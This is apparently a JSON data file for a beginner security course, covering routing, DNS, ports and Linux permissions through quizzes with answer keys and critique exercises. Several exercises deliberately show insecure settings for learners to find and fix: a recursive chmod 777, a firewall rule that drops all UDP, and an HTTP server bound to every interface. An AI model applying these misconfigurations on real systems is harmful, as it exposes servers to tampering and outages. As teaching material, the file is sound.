            "svg": "<svg viewBox=\"0 0 720 200\" role=\"img\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"30\" y=\"80\" width=\"170\" height=\"56\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"115\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">LAN A</text><text x=\"115\" y=\"122\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">10.0.4.0/24</text><rect x=\"290\" y=\"80\" width=\"140\" height=\"56\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">edge router</text><text x=\"360\" y=\"122\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">eth0 .4.1 eth1 .8.1</text><rect x=\"520\" y=\"80\" width=\"170\" height=\"56\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"605\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13.5\">LAN B</text><text x=\"605\" y=\"122\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">172.16.0.0/16</text><line x1=\"200\" y1=\"108\" x2=\"290\" y2=\"108\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><line x1=\"430\" y1=\"108\" x2=\"520\" y2=\"108\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><rect x=\"255\" y=\"20\" width=\"210\" height=\"40\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"38\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">branch net 10.0.7.0/24</text><text x=\"360\" y=\"52\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">via 10.0.4.9</text><line x1=\"360\" y1=\"60\" x2=\"360\" y2=\"80\" stroke=\"hsl(142 76% 36%)\"/><text x=\"620\" y=\"170\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"13\">default 0.0.0.0/0 via 172.16.8.254</text></svg>"
          },
          "recall": "Smaller slash number = bigger network (/16 > /24 > /32). Routers always pick the longest (most specific) matching prefix.",
          "quiz": [
            {
              "q": "Host 10.0.4.77 cannot reach 10.0.7.20. Using the artifact's routing table, which route decides where the packet goes?",
              "o": [
                "default via 10.0.4.1, because default routes always run first",
                "10.0.7.0/24 via 10.0.4.9, because it is the most specific matching prefix",
                "10.0.4.0/24 dev eth0, because 10.0.4.77 is on that interface",
                "172.16.8.0/16 dev eth1, because /16 is larger than /24"
              ],
              "a": 1,
              "why": "Routers use longest-prefix match, so 10.0.7.0/24 beats the 0.0.0.0/0 default route.",
              "d": {
                "0": "Default routes (0.0.0.0/0) are the last resort, used only when no more specific route matches.",
                "2": "10.0.4.0/24 matches the source IP, not the destination IP 10.0.7.20.",
                "3": "172.16.8.0/16 does not match destination 10.0.7.20 at all."
              }
            },
            {
              "q": "How many usable host addresses are in 10.0.4.0/24, and which address in the artifact cannot be given to a host?",
              "o": [
                "256 usable; all addresses from .0 to .255 work on hosts",
                "254 usable; 10.0.4.255 is the broadcast address and cannot be assigned to a host",
                "255 usable; only 10.0.4.0 is reserved",
                "128 usable; the top half is reserved for routers"
              ],
              "a": 1,
              "why": "A /24 has 256 total addresses minus 2 reserved ones: the network address (.0) and broadcast address (.255), leaving 254 usable.",
              "d": {
                "0": "Both the network address (.0) and broadcast address (.255) are reserved.",
                "2": "The broadcast address (.255) is also reserved, not usable for a single host.",
                "3": "Routers use normal host addresses; they do not reserve half the subnet."
              }
            },
            {
              "q": "Interface eth1 is configured as 172.16.8.1/16. A packet arrives for 172.16.9.5. What does the router do?",
              "o": [
                "Drops it because the third octet (9) does not match 8",
                "Delivers it directly on eth1 because 172.16.9.5 is inside 172.16.0.0/16",
                "Sends it to the internet default gateway",
                "Rewrites the destination IP to 172.16.8.5"
              ],
              "a": 1,
              "why": "A /16 mask matches the first two octets (172.16), so 172.16.9.5 is directly connected on eth1.",
              "d": {
                "0": "The third octet only needs to match in a /24 subnet, not a /16.",
                "2": "The connected /16 route is more specific than the default gateway.",
                "3": "Routers forward packets based on destination IP; they do not rewrite host addresses like this."
              }
            },
            {
              "q": "Shrinking eth1's route from 172.16.8.0/21 to /24 caused traffic for 172.16.9.x to leave through the default gateway. What did that do to security?",
              "o": [
                "Eliminated all traffic to 172.16.9.x safely",
                "Encrypted the traffic automatically",
                "Shifted internal traffic onto another network path outside your team's visibility",
                "Improved performance by using fewer bits"
              ],
              "a": 2,
              "why": "Traffic did not stop; it fell back to the default route, sending internal packets through an unexpected path.",
              "d": {
                "0": "The packets were not dropped; they matched the default gateway instead.",
                "1": "Changing a route mask never adds encryption.",
                "3": "Routing local traffic out through a default gateway adds hops and breaks segmentation."
              }
            }
          ]
        },
        {
          "id": "dns",
          "title": "DNS resolution & records",
          "mins": 10,
          "puzzle": {
            "q": "A store moves its website to a brand-new server at 9:00 AM and updates its public address listing. Even though the new server is live, half of its customers still land on the old server for several more minutes. Why didn't everyone switch over instantly?",
            "hint": "Think about what happens when your phone remembers an old saved number instead of looking it up fresh.",
            "answer": "Devices and internet providers temporarily save (cache) website address lookups so they do not have to ask every time. Visitors keep going to the old address until that saved entry expires."
          },
          "analogy": {
            "model": "Think of DNS TTL like a printed phone book: once people have a copy on their desk, updating the master list at the office does not change their copy until the old book expires.",
            "breaks": "Some resolvers ignore very short TTLs or cache negative answers (like 'not found') too, so DNS changes rarely switch over at the exact same second for every user worldwide."
          },
          "practice": {
            "worked": "Look at the dig output: 'app.example.com 300 IN CNAME edge.example.net' and 'edge.example.net 60 IN A 203.0.113.90'. Step 1: Follow the chain from left to right. Step 2: Notice the final IP (203.0.113.90) lives on edge.example.net's A record. Step 3: To move traffic to a new IP, update edge.example.net's A record (or point the CNAME somewhere else).",
            "step2": "A user says the site is down. You run dig for app.example.com and get status NXDOMAIN, while example.com still resolves fine. What does NXDOMAIN mean?",
            "step2sol": "NXDOMAIN means 'Non-Existent Domain': the specific name app.example.com does not exist in the DNS zone (it was deleted or misspelled).",
            "step3": "Emails to user@example.com bounce with 'host not found'. Looking at the artifact's DNS records, which hostname must have a working A record for mail to deliver?",
            "step3sol": "mail.example.com, because the MX record points mail for example.com to mail.example.com.",
            "blank": "In two sentences, explain why a clean DNS lookup does not guarantee you are talking to the real server, and name what technology actually verifies the server's identity."
          },
          "critique": {
            "brief": "Someone edited the example.com DNS zone file. One line violates DNS rules and can break company email.",
            "code": ";; example.com zone file\nexample.com.      IN  CNAME  edge.example.net.\nexample.com.      IN  MX 10  mail.example.com.",
            "fix": "You cannot place a CNAME record at the zone apex (example.com) alongside other records like MX, NS, or SOA. A CNAME says 'this name is an alias for everything', which conflicts with the MX record and breaks email delivery. Fix: use an A/AAAA record (or provider ALIAS/ANAME) at the apex instead."
          },
          "intro": "<p><strong>DNS</strong> (Domain Name System) translates human names like <code>app.example.com</code> into IP addresses like <code>203.0.113.90</code>. Records are cached using a <strong>TTL</strong> (Time To Live, in seconds) so lookups stay fast. Knowing how records chain together helps you debug outages and spot spoofing.</p>",
          "explain": "<div class=\"explain\"><h4>The DNS record types you must know</h4><ul><li><strong>A</strong>: maps a hostname to an IPv4 address (like <code>203.0.113.90</code>).</li><li><strong>AAAA</strong>: maps a hostname to an IPv6 address.</li><li><strong>CNAME</strong>: creates an alias pointing one name to another name (like <code>app.example.com -> edge.example.net</code>).</li><li><strong>MX</strong>: tells the world which mail server handles email for a domain.</li><li><strong>TXT</strong>: holds text notes, heavily used for email security (SPF, DKIM, DMARC) and domain ownership checks.</li></ul><h4>How resolution and caching work</h4><p>When your browser asks for <code>app.example.com</code>, your recursive resolver follows the chain: CNAME to <code>edge.example.net</code>, then A record to <code>203.0.113.90</code>. Each answer is cached for its <strong>TTL</strong> in seconds. If a name does not exist, DNS returns <strong>NXDOMAIN</strong>.</p><h4>DNS is a directory, not proof of identity</h4><p>Standard DNS only tells you what IP address was published for a name. It does not prove the server at that IP is genuinely who it claims to be. That is why HTTPS uses TLS certificates to verify identity after DNS gives you the IP.</p><h4>Common traps</h4><ul><li>You cannot put a <code>CNAME</code> at the root (apex) of a domain (like <code>example.com</code>) alongside <code>MX</code> or <code>NS</code> records; it breaks mail and zone rules.</li><li>Always check TTLs on every link in a CNAME chain before a migration.</li></ul></div>",
          "simple": {
            "title": "Chain ends at an address",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">NAME</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">CNAME</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">A RECORD</text></svg>"
          },
          "artifact": {
            "caption": "dig on app.example.com: a two-hop chain and a failure",
            "type": "terminal",
            "body": "$ dig +noall +answer app.example.com\napp.example.com.    300    IN  CNAME  edge.example.net.\nedge.example.net.   60     IN  A      203.0.113.90\n<span class=\"hl\">legacy.example.com. 86400  IN  CNAME  app.example.com.</span>\n$ dig +noall +answer example.com MX\nexample.com.        3600   IN  MX 10  mail.example.com.\n$ dig +noall +answer missing.example.com\n(no answer)\n$ dig missing.example.com | grep status\n;; -&gt;&gt;HEADER&lt;&lt;- opcode: QUERY, status: NXDOMAIN, id: 4021",
            "notes": "<p><span class=\"an\">Read</span>Resolving app.example.com takes two hops: CNAME to edge.example.net, then that name's A record at 203.0.113.90. The edge A record's TTL of 60 allows fast failover; legacy's 86400 CNAME caches for a full day. NXDOMAIN means the queried name does not exist at all: a different condition from a name that exists with no address.</p>"
          },
          "recall": "A = IPv4, CNAME = alias, MX = mail host, TXT = policy/verification. TTL controls cache time. DNS gives an address, not cryptographic proof.",
          "quiz": [
            {
              "q": "You need to move app.example.com off IP 203.0.113.90. Looking at the artifact's DNS chain, which record holds that IP address?",
              "o": [
                "The MX record for example.com",
                "The A record for edge.example.net, where the CNAME chain ends",
                "The TXT record for example.com",
                "The CNAME record itself stores the IP directly"
              ],
              "a": 1,
              "why": "app.example.com is a CNAME pointing to edge.example.net, and edge.example.net's A record holds 203.0.113.90.",
              "d": {
                "0": "MX records route email, not web traffic for app.example.com.",
                "2": "TXT records hold text policies like SPF, not web server IPs.",
                "3": "A CNAME only points to another domain name, never directly to an IP address."
              }
            },
            {
              "q": "A user reports the site is down. dig returns NXDOMAIN for app.example.com while example.com still works. What happened?",
              "o": [
                "The web server crashed with an HTTP 500 error",
                "The name app.example.com does not exist in DNS (deleted or misspelled)",
                "The TLS certificate expired",
                "Port 443 is blocked by the firewall"
              ],
              "a": 1,
              "why": "NXDOMAIN means the DNS server says that hostname does not exist in the zone.",
              "d": {
                "0": "An HTTP 500 happens after DNS resolves and the browser connects to the web server.",
                "2": "TLS certificate errors happen during the HTTPS handshake, after DNS succeeds.",
                "3": "Firewall blocks cause connection timeouts, not DNS NXDOMAIN responses."
              }
            },
            {
              "q": "Email to @example.com bounces with 'host not found'. Which hostname from the artifact must resolve to an IP for mail to work?",
              "o": [
                "app.example.com",
                "mail.example.com, because the MX record points mail there",
                "edge.example.net",
                "www.example.com"
              ],
              "a": 1,
              "why": "Sending mail servers look up the MX record first, then resolve the hostname it names (mail.example.com).",
              "d": {
                "0": "app.example.com is for the web app, not listed in the MX record.",
                "2": "edge.example.net is the target of the web CNAME, not the mail server.",
                "3": "www.example.com is not listed as the domain's mail exchanger."
              }
            },
            {
              "q": "A teammate says, 'DNS returned 203.0.113.90 for app.example.com, so we know the server at that IP is authentic.' What is wrong with that claim?",
              "o": [
                "DNS only works for IPv6 addresses",
                "DNS only returns a published name-to-IP mapping; it does not cryptographically verify the server",
                "DNS records expire every 1 second",
                "DNS automatically encrypts the connection once it resolves"
              ],
              "a": 1,
              "why": "DNS is a lookup directory, not an identity check. Spoofed DNS or a hijacked IP can send you to the wrong server unless TLS verifies the certificate.",
              "d": {
                "0": "DNS supports both IPv4 (A) and IPv6 (AAAA) records.",
                "2": "TTLs are set per record (often minutes or hours), and TTL does not provide server authentication.",
                "3": "DNS resolution does not encrypt your traffic; protocols like TLS do."
              }
            }
          ]
        },
        {
          "id": "ports",
          "title": "Ports & common protocols",
          "mins": 10,
          "puzzle": {
            "q": "A company moves its remote admin login from the standard port number (22) to an unusual number (2222) so attackers won't find it. A week later, automated attackers still locate it and try guessing passwords. Why did changing the number not hide the service?",
            "hint": "How long does it take a computer to knock on every numbered door in a building?",
            "answer": "Automated scanners check thousands of ports in seconds and identify what service responds. Moving a port only cuts casual noise; it never replaces real firewall rules or strong authentication."
          },
          "analogy": {
            "model": "Think of a port like an apartment number: the IP address gets the letter to the building, and the port number puts it in the right mailbox (port 22 for SSH, port 443 for HTTPS, port 53 for DNS).",
            "breaks": "Any program can listen on any port if it has permission. Seeing port 5985 open does not guarantee WinRM is running there; someone could have started a Python web server on that port."
          },
          "practice": {
            "worked": "Look at the ss -tulpn line for port 5985: 'tcp LISTEN 0.0.0.0:5985 python3'. Step 1: Port 5985 is normally WinRM, but the actual process is python3 (likely a quick python http.server someone forgot to stop). Step 2: It is bound to 0.0.0.0, meaning all interfaces. Result: an accidental, unauthenticated web server is exposed on the network.",
            "step2": "A firewall rule accidentally blocks all UDP traffic while leaving TCP open. Looking at the ss output, which service breaks for most users and why?",
            "step2sol": "DNS (named on UDP 53) degrades. Standard client DNS lookups use UDP port 53, so blocking UDP breaks normal name resolution even if TCP 53 stays open.",
            "step3": "You want to confirm nginx only listens on the internal LAN. Which lines in the artifact show nginx's bind address, and what else still controls external reach?",
            "step3sol": "The nginx lines show 10.0.4.11:80 and 10.0.4.11:443 (LAN IP only). Even so, you must still check the perimeter firewall and NAT rules to confirm nothing forwards external traffic to 10.0.4.11.",
            "blank": "List the three bind address types (127.0.0.1, a specific LAN IP, and 0.0.0.0) and explain in one short sentence each who can reach a service bound to them."
          },
          "critique": {
            "brief": "Someone wrote an iptables firewall rule for web01, which runs its own DNS resolver (named). Spot why DNS breaks.",
            "code": "# /etc/iptables/rules.v4 - web01 (runs its own resolver, named)\n-A INPUT -p tcp --dport 53 -s 10.0.4.0/24 -j ACCEPT\n-A INPUT -p udp -j DROP",
            "fix": "The rules allow TCP port 53 but drop ALL UDP traffic. Most DNS queries from clients use UDP port 53, so normal DNS lookups will time out. Fix: add an explicit allow rule for UDP port 53 from 10.0.4.0/24 before dropping other UDP traffic."
          },
          "intro": "<p>An IP address gets traffic to the right computer; a <strong>port number</strong> (1 to 65535) delivers it to the right program on that computer. Checking which programs are listening (using <code>ss -tulpn</code>) and which IP they bind to (<code>127.0.0.1</code> local-only vs. <code>0.0.0.0</code> all interfaces) is one of the fastest ways to spot unintended exposure.</p>",
          "explain": "<div class=\"explain\"><h4>Common ports to recognize on sight</h4><ul><li><strong>22/TCP</strong>: SSH (remote shell login)</li><li><strong>53/UDP &amp; TCP</strong>: DNS (standard lookups use UDP; large answers and zone transfers use TCP)</li><li><strong>80/TCP</strong>: HTTP (unencrypted web)</li><li><strong>443/TCP</strong>: HTTPS (encrypted web)</li><li><strong>3306/TCP</strong>: MySQL database | <strong>3389/TCP</strong>: RDP (Windows Remote Desktop)</li></ul><h4>Reading bind addresses in ss -tulpn</h4><p>The address before the colon tells you who can reach the listener:</p><ul><li><code>127.0.0.1:port</code>: loopback only (only programs on the same machine can connect).</li><li><code>10.0.4.11:port</code>: bound to one specific interface (for example, the internal LAN).</li><li><code>0.0.0.0:port</code>: bound to <strong>every</strong> network interface on the machine (local, LAN, and public if present).</li></ul><h4>Common traps</h4><ul><li>Never guess what is running from the port number alone. Always check the process name (<code>-p</code> in <code>ss -tulpn</code>) or service banner.</li><li>Blocking UDP 53 while leaving TCP 53 open still breaks normal DNS, because most clients query over UDP first.</li></ul></div>",
          "simple": {
            "title": "Address finds host, port finds service",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"80\" y=\"45\" width=\"280\" height=\"50\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"220\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">IP ADDRESS</text><rect x=\"400\" y=\"45\" width=\"280\" height=\"50\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"540\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">PORT = SERVICE</text></svg>"
          },
          "artifact": {
            "caption": "ss -tulpn on web01: what is listening",
            "type": "terminal",
            "body": "$ ss -tulpn\nNetid State  Local Address:Port   Process\ntcp   LISTEN 0.0.0.0:22            sshd\nudp   UNCONN 0.0.0.0:53            named      <span class=\"cm\"># normal queries ride UDP 53</span>\ntcp   LISTEN 0.0.0.0:53            named      <span class=\"cm\"># TCP 53 for large/zone answers</span>\ntcp   LISTEN 10.0.4.11:80          nginx\ntcp   LISTEN 10.0.4.11:443         nginx\n<span class=\"err\">tcp   LISTEN 0.0.0.0:5985          python3 -m http.server 5985</span>\n<span class=\"cm\"># 5985 = the WinRM default port; here served by a python http.server</span>",
            "notes": "<p><span class=\"an\">Read</span>The python3 listener on <strong>5985</strong>: the port admins expect WinRM on: is bound to <strong>0.0.0.0</strong>, every interface, unlike nginx which pins itself to 10.0.4.11. An unauthenticated file server squatting on a management port and bound everywhere is exactly what an external scan surfaces first.</p>"
          },
          "recall": "IP = host, port = program. 127.0.0.1 = local only, specific IP = one interface, 0.0.0.0 = everywhere. Verify the process, not just the port.",
          "quiz": [
            {
              "q": "An external scanner hits 203.0.113.50:5985 and gets an HTTP page back. Based on the ss -tulpn artifact, what is actually answering?",
              "o": [
                "Windows WinRM, because port 5985 is reserved for Windows",
                "A python3 HTTP server bound to 0.0.0.0 (all interfaces) on port 5985",
                "nginx serving a backup admin page",
                "sshd running in HTTP fallback mode"
              ],
              "a": 1,
              "why": "The process column shows python3 listening on 0.0.0.0:5985. Never assume a port number guarantees which program is running.",
              "d": {
                "0": "Port numbers are conventions, not locks; this Linux host is running python3 on 5985, not WinRM.",
                "2": "nginx in the artifact is only bound to 10.0.4.11 on ports 80 and 443.",
                "3": "sshd is listening on port 22 and does not serve HTTP pages."
              }
            },
            {
              "q": "A firewall change blocks UDP traffic while leaving TCP open. Which service in the artifact breaks for most clients?",
              "o": [
                "SSH on port 22, because SSH requires UDP",
                "DNS (named), because standard DNS queries use UDP port 53",
                "nginx on port 443, because HTTPS only uses UDP",
                "None: all internet services run on TCP"
              ],
              "a": 1,
              "why": "Standard DNS lookups use UDP port 53, so blocking UDP breaks normal DNS resolution.",
              "d": {
                "0": "SSH runs over TCP port 22, not UDP.",
                "2": "Standard HTTPS runs over TCP port 443 (though HTTP/3 can use QUIC/UDP, TCP 443 still works).",
                "3": "DNS, DHCP, NTP, and many VPNs rely on UDP."
              }
            },
            {
              "q": "You need to confirm nginx only accepts connections from the internal LAN. Which artifact lines check its binding, and what else matters?",
              "o": [
                "nginx binds to 10.0.4.11:80 and :443 (LAN IP only), and the perimeter firewall/NAT still controls external access",
                "The 0.0.0.0:53 line proves nginx is LAN-only",
                "The 127.0.0.1 line proves nginx is reachable from the whole LAN",
                "Port 443 automatically blocks non-LAN traffic"
              ],
              "a": 0,
              "why": "Binding to 10.0.4.11 restricts the local listener to the LAN interface, while perimeter firewall/NAT rules confirm nothing forwards external traffic to it.",
              "d": {
                "1": "0.0.0.0:53 is named (DNS) listening on all interfaces, not nginx.",
                "2": "127.0.0.1 is loopback (same machine only), not reachable from other LAN hosts.",
                "3": "Port numbers never enforce network boundaries on their own."
              }
            },
            {
              "q": "The team fixes the exposed python3 server two ways: they rebind it to 127.0.0.1 AND block port 5985 at the perimeter firewall. What security principle is this?",
              "o": [
                "Security through obscurity",
                "Defense in depth (layering two controls so one mistake does not expose the service)",
                "Risk transfer",
                "Non-repudiation"
              ],
              "a": 1,
              "why": "Combining host binding (127.0.0.1) with a firewall block gives you two independent layers of protection.",
              "d": {
                "0": "Obscurity means hiding a service without blocking access (like moving SSH to another port); here access is actually blocked.",
                "2": "Risk transfer shifts financial impact to another party, like buying insurance.",
                "3": "Non-repudiation proves who took an action using logs and signatures."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "A packet capture on the web server shows client SYN packets arriving, no SYN-ACK replies leaving, and empty HTTP logs. Which layer do you troubleshoot first?",
          "o": [
            "Layer 7: the web app must be crashing on every request",
            "Layer 4: the TCP handshake is failing before the web app ever sees a request",
            "Layer 2: the client is using the wrong MAC address",
            "Layer 6: TLS encryption is failing"
          ],
          "a": 1,
          "why": "If SYN arrives and no SYN-ACK leaves, the Layer 4 TCP handshake never completes, so Layer 7 HTTP never even runs.",
          "d": {
            "0": "The app cannot crash on a request it never received; the connection stopped at Layer 4.",
            "2": "If Layer 2 MAC delivery failed, the client's SYN packets would never reach the server.",
            "3": "TLS only starts after the TCP 3-way handshake finishes."
          }
        },
        {
          "q": "A router has '10.0.7.0/24 via 10.0.4.9' and 'default via 172.16.8.254'. A packet for 10.0.7.20 arrives. Which route wins and why?",
          "o": [
            "The default route, because defaults are checked first",
            "10.0.7.0/24, because longest-prefix match (/24) always beats /0",
            "10.0.4.0/24, because the packet came from that subnet",
            "10.0.7.0/24 only runs if the default gateway goes offline"
          ],
          "a": 1,
          "why": "Routers always pick the most specific matching destination prefix: /24 beats the 0.0.0.0/0 default route.",
          "d": {
            "0": "Default routes (0.0.0.0/0) are always the last resort when no more specific prefix matches.",
            "2": "Standard routing matches the destination IP (10.0.7.20), not the source interface.",
            "3": "Specific static routes take priority over the default route even when the default gateway is healthy."
          }
        },
        {
          "q": "app.example.com has a 60-second A record, and legacy.example.com is a CNAME pointing to app.example.com with an 86400-second (24-hour) TTL. Why does that matter during a migration?",
          "o": [
            "It does not matter because CNAMEs are never cached",
            "Resolvers can cache legacy.example.com for up to 24 hours, keeping some users on the old path",
            "The MX record overrides CNAME TTLs during a migration",
            "The 60-second A record forces the 24-hour CNAME cache to expire early"
          ],
          "a": 1,
          "why": "Every DNS record caches for its own TTL. A 24-hour CNAME TTL stays cached long after a 60-second A record updates.",
          "d": {
            "0": "DNS resolvers cache CNAME records just like A records.",
            "2": "MX records only handle email routing and do not override web CNAME TTLs.",
            "3": "A shorter TTL on one record does not force resolvers to drop a separate record with a longer TTL."
          }
        },
        {
          "q": "ss -tulpn shows python3 listening on 0.0.0.0:5985 and nginx listening on 10.0.4.11:80/443. What is the security difference?",
          "o": [
            "None: 0.0.0.0 and a specific IP behave the same way",
            "python3 accepts connections on every interface (including external ones), while nginx only listens on the LAN IP",
            "nginx's config is broken because services must bind to 0.0.0.0",
            "0.0.0.0 means localhost-only access"
          ],
          "a": 1,
          "why": "Binding to 0.0.0.0 exposes a listener on every network interface on the host; binding to 10.0.4.11 restricts it to that single interface.",
          "d": {
            "0": "0.0.0.0 listens on all interfaces, whereas a specific IP listens on just one.",
            "2": "Binding to a specific internal IP is a standard hardening practice, not an error.",
            "3": "127.0.0.1 is localhost-only; 0.0.0.0 is the opposite (all interfaces)."
          }
        },
        {
          "q": "DNS returns 'MX 10 mail.example.com' for example.com, but mail.example.com has no A or AAAA record. What happens to incoming email?",
          "o": [
            "Email automatically delivers to example.com's web server instead",
            "Email delivery fails because sending servers cannot resolve mail.example.com to an IP address",
            "Email uses the CNAME record for app.example.com instead",
            "Email waits for the MX TTL to expire and then delivers"
          ],
          "a": 1,
          "why": "An MX record only gives a hostname. Senders must resolve that hostname to an IP address (A/AAAA) to deliver mail.",
          "d": {
            "0": "Once an MX record exists, mail servers try to resolve that MX target rather than silently falling back.",
            "2": "Mail servers do not guess unrelated web subdomains like app.example.com.",
            "3": "Waiting for TTL expiry does not create a missing A/AAAA record."
          }
        }
      ]
    },
    {
      "id": "linux",
      "title": "Linux & OS Security Basics",
      "code": "LIN",
      "skill": "Read Linux file permissions, sudo rules, running processes, and system logs with confidence.",
      "blurb": "Essential Linux security skills: permissions, privilege, processes, and reading system logs.",
      "tags": "permissions chmod rwx setuid sudo passwd users processes ps systemctl cron persistence logs journalctl auth.log evidence",
      "subs": [
        {
          "id": "perms",
          "title": "Filesystem & permissions",
          "mins": 12,
          "puzzle": {
            "q": "You give a teammate permission to read a specific document inside a locked filing cabinet, but you forget to give them a key to the cabinet itself. When they try to read the document, they are blocked. Why?",
            "hint": "Can you open a file if you are not allowed to enter the folder holding it?",
            "answer": "Permissions apply to both folders and files. Even if a file is readable by everyone, a user still needs permission to pass through the parent folder to reach it."
          },
          "analogy": {
            "model": "Think of Linux permissions like a hotel: owner bits are your private room key, group bits are the staff master key for that floor, and other bits are what any visitor in the lobby can do.",
            "breaks": "Special bits like setuid (s) act like a staff badge that temporarily gives any guest master-key powers while running one specific program. A bug in a root-owned setuid binary hands over the whole server."
          },
          "practice": {
            "worked": "Look at app.conf in the artifact: '-rw-r----- 1 deploy webteam'. Step 1: Owner (deploy) has rw- (read and write). Step 2: Group (webteam) has r-- (read only). Step 3: Others have --- (no access). Result: a webteam member can read app.conf, but cannot edit it.",
            "step2": "Look at deploy-helper: '-rwsr-xr-x 1 root root'. Why should a security reviewer inspect this file carefully?",
            "step2sol": "The 's' in rws means setuid is enabled and the file is owned by root. Any local user who executes deploy-helper runs it with root privileges, making it a prime privilege-escalation target.",
            "step3": "A contractor is not the owner and not in webteam, and only needs to read README. Which permission group applies to them, and what minimum bits do they need on README?",
            "step3sol": "The 'others' group applies to them. They need r-- (read only, 4) on README, plus --x (execute/traverse) on the parent folder so they can reach it.",
            "blank": "In two or three short sentences, explain what 'chmod 640 app.conf' sets for owner, group, and others, and why it is much safer than 'chmod 777 app.conf'."
          },
          "critique": {
            "brief": "Someone tried to make /srv/shared usable by the webteam group with one command. Spot the security mistake.",
            "code": "# make /srv/shared usable by the whole webteam\n$ chmod -R 777 /srv/shared\n$ ls -ld /srv/shared\ndrwxrwxrwx  12 deploy webteam 4096 May 12 09:10 /srv/shared",
            "fix": "chmod -R 777 gives read, write, and execute permissions to EVERY user on the server, not just webteam. Any compromised service account can now tamper with shared code or drop malicious binaries. Fix: set group ownership to webteam and use chmod 770 on folders and 660 on files."
          },
          "intro": "<p>Every file and folder in Linux has three permission groups: <strong>owner</strong>, <strong>group</strong>, and <strong>others</strong>. Each group gets <code>r</code> (read), <code>w</code> (write), and <code>x</code> (execute). On a folder, <code>x</code> means you can enter it; without <code>x</code> on the parent folder, even a readable file inside stays blocked.</p>",
          "explain": "<div class=\"explain\"><h4>Reading ls -l permissions</h4><p>A permission string like <code>-rw-r-----</code> has 10 characters: the first is the type (<code>-</code> for file, <code>d</code> for directory), followed by three 3-letter groups for <strong>owner</strong>, <strong>group</strong>, and <strong>others</strong>.</p><ul><li><code>r</code> (4) = read file contents (or list folder names).</li><li><code>w</code> (2) = edit file (or add/delete files inside a folder).</li><li><code>x</code> (1) = run a program/script (or enter a folder to reach files inside).</li></ul><p>Numbers like <code>640</code> just add those values up per group: owner <code>rw-</code> (4+2=6), group <code>r--</code> (4), others <code>---</code> (0).</p><h4>Special bits to watch closely</h4><p>If you see an <code>s</code> in the owner execute spot (like <code>-rwsr-xr-x</code> owned by <code>root</code>), that is the <strong>setuid</strong> bit. Anyone who runs that program temporarily runs with the file owner's privileges (root). Attackers hunt for misconfigured setuid binaries to escalate privileges.</p><h4>Common traps</h4><ul><li>Never run <code>chmod -R 777</code> to fix a permission error. It makes every file world-writable and executable by any local user.</li><li>Being on a private IP (like <code>10.0.4.11</code>) does not make a world-readable config file safe; any compromised local account or web app on that server can still read it.</li></ul></div>",
          "simple": {
            "title": "First matching triple wins",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"40\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"135\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"15\">OWNER FIRST</text><rect x=\"265\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"360\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">GROUP</text><rect x=\"490\" y=\"40\" width=\"190\" height=\"60\" fill=\"none\" stroke=\"hsl(217 28% 45%)\" stroke-width=\"1.4\"/><text x=\"585\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 25% 86%)\" font-family=\"monospace\" font-size=\"15\">OTHERS</text></svg>"
          },
          "artifact": {
            "caption": "ls -l /srv/deploy: one directory, three owners",
            "type": "terminal",
